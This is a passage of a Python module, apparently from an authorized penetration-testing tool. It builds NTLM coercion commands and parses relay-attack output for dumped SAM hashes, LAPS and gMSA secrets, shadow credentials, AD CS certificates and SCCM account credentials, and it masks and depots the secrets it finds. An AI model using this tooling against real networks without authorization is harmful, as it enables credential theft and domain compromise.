        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", stars if mask else req._hashes()]
    else:  # aes_key
        argv += ["--aesKey", stars if mask else req.aes_key]
    argv += ["-M", "coerce_plus", "-o", f"LISTENER={req.listener_ip}"
             + (f":{req.listener_port}" if req.listener_port else ""), f"METHOD={req.method.value}"]

    secret_values = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars}
    for arg in argv:
        if arg in secret_values:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_coerce_command(req: CoerceRequest) -> str:
    """Coercion command line for the operator, with the triggering secret masked."""
    return " ".join(build_coerce_argv(req, mask=True))


# ---- loot / change parsers (formats verified from impacket attacks/ modules) -----------------
#
# These are PURE extractors. Each splits METADATA (safe to log — recorded as a ChangeRecord) from
# SECRETS (depot-bound — a password, a PFX). The caller (the relay ingest) enforces the split: the
# secret fields go to the depot (encrypted) and the SHRED of the on-disk loot; only the metadata is
# logged. Same division of labour as every other tool: parse here, ingest decides hygiene.
#
# A CRITICAL fact drives the runner, confirmed from the attacks modules: ntlmrelayx writes the loot
# to DISK IN THE CLEAR by default — SAM hashes to <lootdir>/<host>_samhashes, the ESC8 PFX to
# <lootdir>/<name>.pfx with NO encryption, the shadow-credentials PFX to a cwd-relative path — and
# prints the generated passwords to STDOUT. So the runner MUST run it with cwd + lootdir pointed at
# an EPHEMERAL per-session directory, move every secret into the depot, and SHRED those files. The
# parsers below find what to collect; keeping it off disk-in-the-clear is the runner's job.

import re as _re  # local alias; the module already imports re at top

_SAM_DONE = _re.compile(r"Done dumping SAM hashes for host:\s*(?P<host>\S+)")
_LSA_DONE = _re.compile(r"Done dumping LSA secrets for host:\s*(?P<host>\S+)")
_EXEC_DONE = _re.compile(r"Executed specified command on host:\s*(?P<host>\S+)")
# RBCD: metadata only, no secret. NOTE the module's log line is misspelled ("modified succesfully!",
# one 's'); match the stem so this survives both the current typo and a future spelling fix.
_RBCD_OK = _re.compile(r"Delegation rights modified succe")
_RBCD_WHO = _re.compile(r"(?P<actor>\S+) can now impersonate users on (?P<target>\S+) via S4U2Proxy")
# add-computer: the generated password is a SECRET (new machine account we created)
_ADDCOMP_LDAP = _re.compile(r"Adding new computer with username:\s*(?P<name>\S+)\s+and password:\s*(?P<pw>\S+)\s+result: OK")
_ADDCOMP_SMB = _re.compile(r"Successfully added machine account\s*(?P<name>\S+)\s+with password\s*(?P<pw>\S+)")
# shadow credentials: the keyCredentialLink is the AD write (metadata); the PFX + its password are secret
_SHADOW_OK = _re.compile(r"Updated the msDS-KeyCredentialLink attribute of the target object")
_SHADOW_PFX = _re.compile(r"Saved PFX \(#PKCS12\) certificate & key at path:\s*(?P<path>.+?)\s*$")
_SHADOW_PW = _re.compile(r"Must be used with password:\s*(?P<pw>\S+)")
# ESC8 / AD CS: the minted certificate is a secret (PFX, unencrypted on disk)
_ADCS_GOT = _re.compile(r"GOT CERTIFICATE! ID\s*(?P<id>\S+)")
_ADCS_WROTE = _re.compile(r"Writing PKCS#12 certificate to\s*(?P<path>.+?)\s*$")
# SCCM policies relay (Misconfiguration-Manager CRED-8): the Network Access Account creds are the
# payoff and a SECRET. sccmpoliciesattack.py logs them as: Retrieved NAA account credentials:
# 'DOMAIN\user:password'. The username is the part before the FIRST colon (NAA usernames carry no
# colon); the password is the rest (it may). The same creds also land in policies.raw/json under the
# CWD-relative loot dir, which the runner shreds -- stdout is the clean extraction point.
_SCCM_NAA = _re.compile(r"Retrieved NAA account credentials:\s*'(?P<cred>.*)'")
# SCCM DP looting (CRED-6): metadata only -- the downloaded files are reviewed off the ephemeral dir.
_SCCM_DP_PKGS = _re.compile(r"Found\s+(?P<n>\d+)\s+packages")
_SCCM_DP_FILE = _re.compile(r"Package\s+\S+\s+-\s+downloaded file\s+(?P<file>.+?)\s*$")


def parse_relay_outcome(stdout: str) -> dict:
    """Extract structured results from an ntlmrelayx run's stdout. Returns a dict that SEPARATES
    metadata (safe to log) from secret-bearing fields (depot-bound). Fields:
      sam_done/lsa_done/exec_done: bool — a dump/exec completed (the hashes themselves come from the
        loot FILES, read + shredded by the runner, parsed with parse_sam_hashes).
      changes: list[dict] — AD writes as METADATA only (kind/object/value/revert_hint), never secret.
      computer: {name, password} | None — a machine account we created; password is SECRET (depot).
      shadowcred: {pfx_path, pfx_password} | None — path + password are SECRET (depot + shred).
      adcs: {cert_id, pfx_path} | None — the PFX file is SECRET (depot + shred); unencrypted on disk.
      sccm_naa: list[{username, password}] — SCCM Network Access Account creds (CRED-8); SECRET (depot).
      sccm_dp: {packages, files} | None — SCCM DP looting (CRED-6) counts; METADATA only (safe to log).
    The secret fields exist so the runner can move them to the depot; they must never be logged."""
    out: dict = {"sam_done": False, "lsa_done": False, "exec_done": False,
                 "changes": [], "computer": None, "shadowcred": None, "adcs": None,
                 "sccm_naa": [], "sccm_dp": None}
    actor = target = None
    rbcd_ok = shadow_ok = False
    dp_files = 0
    dp_pkgs = None
    for line in stdout.splitlines():
        if _SAM_DONE.search(line):
            out["sam_done"] = True
        if _LSA_DONE.search(line):
            out["lsa_done"] = True
        if _EXEC_DONE.search(line):
            out["exec_done"] = True
        if _RBCD_OK.search(line):
            rbcd_ok = True
        m = _RBCD_WHO.search(line)
        if m:
            actor, target = m.group("actor"), m.group("target")
        for rx in (_ADDCOMP_LDAP, _ADDCOMP_SMB):
            m = rx.search(line)
            if m:
                out["computer"] = {"name": m.group("name"), "password": m.group("pw")}
        if _SHADOW_OK.search(line):
            shadow_ok = True
        m = _SHADOW_PFX.search(line)
        if m:
            out["shadowcred"] = {**(out["shadowcred"] or {}), "pfx_path": m.group("path")}
        m = _SHADOW_PW.search(line)
        if m:
            out["shadowcred"] = {**(out["shadowcred"] or {}), "pfx_password": m.group("pw")}
        m = _ADCS_GOT.search(line)
        if m:
            out["adcs"] = {**(out["adcs"] or {}), "cert_id": m.group("id")}
        m = _ADCS_WROTE.search(line)
        if m:
            out["adcs"] = {**(out["adcs"] or {}), "pfx_path": m.group("path")}
        m = _SCCM_NAA.search(line)
        if m:
            cred = m.group("cred")
            user, sep, pw = cred.partition(":")   # split on the FIRST colon; password keeps any ':'
            if sep:
                out["sccm_naa"].append({"username": user, "password": pw})
        if _SCCM_DP_FILE.search(line):
            dp_files += 1
        m = _SCCM_DP_PKGS.search(line)
        if m:
            dp_pkgs = int(m.group("n"))

    if dp_pkgs is not None or dp_files:
        out["sccm_dp"] = {"packages": dp_pkgs or 0, "files": dp_files}

    if rbcd_ok and actor and target:
        out["changes"].append({
            "kind": "rbcd", "object": target, "value": actor,
            "revert_hint": f"clear msDS-AllowedToActOnBehalfOfOtherIdentity on {target} "
                           f"(it now trusts {actor} for S4U2Proxy)",
        })
    if out["computer"]:
        out["changes"].append({
            "kind": "computer_added", "object": out["computer"]["name"], "value": "",
            "revert_hint": f"delete the computer account {out['computer']['name']} from the directory",
        })
    if shadow_ok:
        out["changes"].append({
            "kind": "shadowcred", "object": "(shadow target)", "value": "",
            "revert_hint": "remove the added key from the target's msDS-KeyCredentialLink attribute",
        })
    return out


_COERCE_VULN = _re.compile(r"VULNERABLE,\s*(?P<method>\w+)")
_COERCE_OK = _re.compile(r"Exploit Success,\s*(?P<detail>.+?)\s*$")


def parse_coerce(text: str) -> dict:
    """What a coerce_plus run reported. Metadata only — a coercion produces no secret of its own
    (the secret it triggers lands at the relay LISTENER, not here). Formats verified from the module:
    'VULNERABLE, <method>' (highlight) and 'Exploit Success, <pipe>\\<method>' (highlight)."""
    vulnerable: list[str] = []
    exploited: list[str] = []
    for line in text.splitlines():
        m = _COERCE_VULN.search(line)
        if m:
            vulnerable.append(m.group("method"))
        m = _COERCE_OK.search(line)
        if m:
            exploited.append(m.group("detail"))
    return {"vulnerable": sorted(set(vulnerable)), "exploited": exploited}


def parse_sam_hashes(text: str, *, host: str = "") -> list[dict]:
    """Pull {account, realm, nt_hash} out of a relayed SAM dump file. The file is secretsdump's
    SAMHashes export: the same user:rid:lm:nt::: format as an NTDS dump (local accounts, so usually
    no domain prefix). Reuses the NTDS parser so there is one audited credential-line regex; the
    account is strictly filtered and machine accounts are skipped there. host is attached for found_on."""
    from . import dcsync  # one audited NTLM-line parser, shared
    rows = dcsync.parse_ntds(text)
    for r in rows:
        r.setdefault("found_on", host)
    return rows


# ---- what the LDAP dump and the SMB exec leave behind -------------------------------------------
# ntlmrelayx attacks/ldapattack.py (read 2026-12-10): the LAPS and gMSA dumps go to FILES in the
# listener's working directory -- "laps-dump-<login>-<n>" with "DN:<dn>" and "Password:<pw>" lines
# alternating, and "gmsa-dump-<login>-<n>" with "<sam>:::<nt hash>" per line. They were never read:
# the collection looked at the SAM files and the PFX only, so a relayed LDAP dump brought nothing
# back and the files were shredded with the workspace.
_LAPS_DN = _re.compile(r"^DN:(?P<dn>CN=.+?,(?P<rest>(?:OU|DC)=.+))$")
_LAPS_PW = _re.compile(r"^Password:(?P<pw>.+)$")
_CN = _re.compile(r"^CN=(?P<cn>[^,]+)")
_DC = _re.compile(r"DC=([^,]+)", _re.I)
_GMSA = _re.compile(r"^(?P<account>[A-Za-z0-9_.-]{1,64}\$?):::(?P<nt>[0-9a-fA-F]{32})$")
# smbattack.py prints the command's output with print(), i.e. without a log prefix, right after
# "Executed specified command on host: <host>"; the next logged line ([*], [**], [-]) ends it.
_EXEC_DONE = _re.compile(r"Executed specified command on host: (?P<host>\S+)")
_LOGGED = _re.compile(r"^\[\*{1,2}\]|^\[-\]")
# ldapattack.py dumpADCS(): "Found ADCS enrollment service `<name>` on host `<host>`, offering
# templates: <templates or None>" and "No ADCS enrollment service found".
_ADCS_SERVICE = _re.compile(
    r"Found ADCS enrollment service `(?P<name>[^`]+)` on host `(?P<host>[^`]+)`")
EXEC_OUTPUT_CAP = 8000


def parse_laps_dump(text: str) -> list[dict]:
    """{computer, password, realm} per line pair of a relayed LAPS dump. The password is a SECRET:
    returned for the depot, never for a record."""
    out: list[dict] = []
    computer = realm = ""
    for raw in text.splitlines():
        line = raw.rstrip("\r\n")
        m = _LAPS_DN.match(line)
        if m:
            cn = _CN.match(m.group("dn"))
            computer = cn.group("cn") if cn else ""
            realm = ".".join(part for part in _DC.findall(m.group("rest")))
            continue
        m = _LAPS_PW.match(line)
        if m and computer:
            pw = m.group("pw").strip()
            if pw and pw.lower() != "none":
                out.append({"computer": computer, "password": pw, "realm": realm.lower()})
    return out


def parse_gmsa_dump(text: str) -> list[dict]:
    """{account, nt_hash} per line of a relayed gMSA dump. The hash is a SECRET: for the depot."""
    out: list[dict] = []
    for line in text.splitlines():
        m = _GMSA.match(line.strip())
        if m:
            out.append({"account": m.group("account"), "nt_hash": m.group("nt").lower()})
    return out


def parse_exec_output(stdout: str) -> str:
    """What an smb_exec relay's command printed: the unlogged lines after the "Executed specified
    command" line. This is the TARGET's text (bounded): for the session and its artifact, never the
    evidence log."""
    return _unlogged_after(r"Executed specified command on host: \S+", stdout)


def parse_query_output(stdout: str) -> str:
    """What an mssql_query relay's statements printed: the unlogged lines after each "Executing
    SQL:" line (ntlmrelayx attacks/mssqlattack.py calls printReplies() and printRows() there). The
    TARGET's text (bounded): for the session and its artifact, never the evidence log."""
    return _unlogged_after(r"Executing SQL: ", stdout)


def _unlogged_after(marker: str, stdout: str) -> str:
    """The lines print()ed after a logged marker line, up to the next logged line."""
    lines: list[str] = []
    started = False
    for raw in stdout.splitlines():
        if _LOGGED.match(raw):
            started = bool(_re.search(marker, raw))
            continue
        if started:
            lines.append(raw)
    return "\n".join(lines).strip()[:EXEC_OUTPUT_CAP]


# The SCCM DP attack (httpattacks/sccmdpattack.py) writes what it downloads under
# "<host>_<timestamp>_sccm_dp_loot/packages/<package>/<file>" in the listener's working directory,
# and an index.txt beside it. The files are scripts, configuration and certificates: the target's
# text, kept for the operator and the assistant to read.
FILE_CAP = 65536          # the depot's limit on one value
DP_FILE_CAP = 200         # files kept from one session


def parse_dp_loot(root) -> tuple[list[dict], int]:
    """The files a relayed SCCM DP attack downloaded, under a workspace root: (the files, how many
    were skipped). Each file is {path, b64, size}. A file above the depot's limit, or empty, is
    skipped and counted, not cut: a half a script is worse than a count. `root` is a pathlib Path
    because the runner hands one in; nothing else in this module touches the disk."""
    skipped, kept = 0, []
    for path in sorted(root.glob("*_sccm_dp_loot/packages/**/*")):
        if not path.is_file():
            continue
        if len(kept) >= DP_FILE_CAP:
            skipped += 1
            continue
        data = path.read_bytes()
        if len(data) > FILE_CAP or not data:
            skipped += 1
            continue
        kept.append({"path": str(path.relative_to(root)).replace("\\", "/"), "size": len(data),
                     "b64": base64.b64encode(data).decode("ascii")})
    return kept, skipped


def parse_adcs_services(stdout: str) -> list[dict]:
    """The enrollment services a relayed ADCS dump saw: name and host. Metadata only -- it is what
    tells the operator where the web enrollment to relay to lives."""
    seen: list[dict] = []
    for raw in stdout.splitlines():
        m = _ADCS_SERVICE.search(raw)
        if m and len(seen) < 50:
            row = {"service": m.group("name"), "host": m.group("host")}
            if row not in seen:
                seen.append(row)
    return seen
